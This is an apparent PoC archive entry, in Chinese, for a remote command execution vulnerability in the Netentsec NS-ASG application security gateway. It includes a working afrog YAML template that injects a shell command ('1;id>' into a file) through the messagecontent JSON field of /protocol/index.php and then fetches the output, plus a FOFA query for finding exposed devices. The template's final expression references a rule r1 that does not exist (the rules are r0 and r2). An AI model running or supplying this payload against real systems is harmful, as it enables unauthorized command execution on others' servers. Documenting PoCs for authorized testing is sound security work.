---
title: 'netentsec-ns-asg-index-php-rce: 网康NS-ASG安全网关index.php远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: 网康
product: netentsec NS ASG
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/netentsec-ns-asg-index-php-rce.yaml
biupoc_url: https://poc.biu.life/ti/aqQMrkoP15SXl9E4P4n6wXvJMuxQ3rsM9Z7B8lEmKakVPFEs_fDSl5jjipqj3j1iHqRkHlmfWxjacPQwlBr9nEwyKO4WcDVn_G9D-1xTBRIO9eeM9cLOwdzMMu0sd3S5inaRi7hSmYqPbuO-jy4
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%BD%91%E5%BA%B7-NS-ASG%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3-index.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/poc/DVB-2023-4072.html
- https://github.com/emadshanab/goby-poc6/blob/master/Netentsec-NS-ASG-index.php-RCE.json
- https://blog.csdn.net/qq_39342001/article/details/136779572
- https://trustcomputing.com.cn/bbs/viewthread.php?tid=475
- https://peiqi.wgpsec.org/wiki/iot/%E7%BD%91%E5%BA%B7-NS-ASG%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3-index.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/Nriver/wy876-POC/blob/main/%E7%BD%91%E5%BA%B7%E7%A7%91%E6%8A%80/%E7%BD%91%E5%BA%B7%E7%A7%91%E6%8A%80%20NS-ASG%20%E5%BA%94%E7%94%A8%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(CVE-2024-2330).md
---

# netentsec-ns-asg-index-php-rce: 网康NS-ASG安全网关index.php远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aqQMrkoP15SXl9E4P4n6wXvJMuxQ3rsM9Z7B8lEmKakVPFEs_fDSl5jjipqj3j1iHqRkHlmfWxjacPQwlBr9nEwyKO4WcDVn_G9D-1xTBRIO9eeM9cLOwdzMMu0sd3S5inaRi7hSmYqPbuO-jy4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：netentsec NS ASG
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

网康 NS-ASG安全网关 index.php文件存在远程命令执行漏洞，攻击者通过构造特殊的请求包可以获取服务器权限fofa: title=="网康 NS-ASG 应用安全网关"

## PoC

```yaml
id: netentsec-ns-asg-index-php-rce

info:
  name: 网康NS-ASG安全网关index.php远程命令执行漏洞
  author: avic123
  severity: critical
  verified: true
  description: |-
    网康 NS-ASG安全网关 index.php文件存在远程命令执行漏洞，攻击者通过构造特殊的请求包可以获取服务器权限
    fofa: title=="网康 NS-ASG 应用安全网关"
  reference:
    - https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%BD%91%E5%BA%B7-NS-ASG%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3-index.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
  tags: netentsec,rce
  created: 2025/03/18

set:
  randstr: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /protocol/index.php
      body: |
        jsoncontent={"protocolType":"getsysdatetime","messagecontent":"1;id>{{randstr}}.txt;"}
    expression: >-
      response.status == 200
  r2:
    request:
      method: GET
      path: /protocol/{{randstr}}.txt
    expression: >-
      response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.raw)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_netentsec-ns-asg-index-php-rce-网康ns-asg安全网关index-php远程命令执行漏洞.yaml`](../../pocs/2025/2025_netentsec-ns-asg-index-php-rce-网康ns-asg安全网关index-php远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/netentsec-ns-asg-index-php-rce.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%BD%91%E5%BA%B7-NS-ASG%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3-index.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/poc/DVB-2023-4072.html
- https://github.com/emadshanab/goby-poc6/blob/master/Netentsec-NS-ASG-index.php-RCE.json
- https://blog.csdn.net/qq_39342001/article/details/136779572
- https://trustcomputing.com.cn/bbs/viewthread.php?tid=475
- https://peiqi.wgpsec.org/wiki/iot/%E7%BD%91%E5%BA%B7-NS-ASG%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3-index.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/Nriver/wy876-POC/blob/main/%E7%BD%91%E5%BA%B7%E7%A7%91%E6%8A%80/%E7%BD%91%E5%BA%B7%E7%A7%91%E6%8A%80%20NS-ASG%20%E5%BA%94%E7%94%A8%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(CVE-2024-2330).md
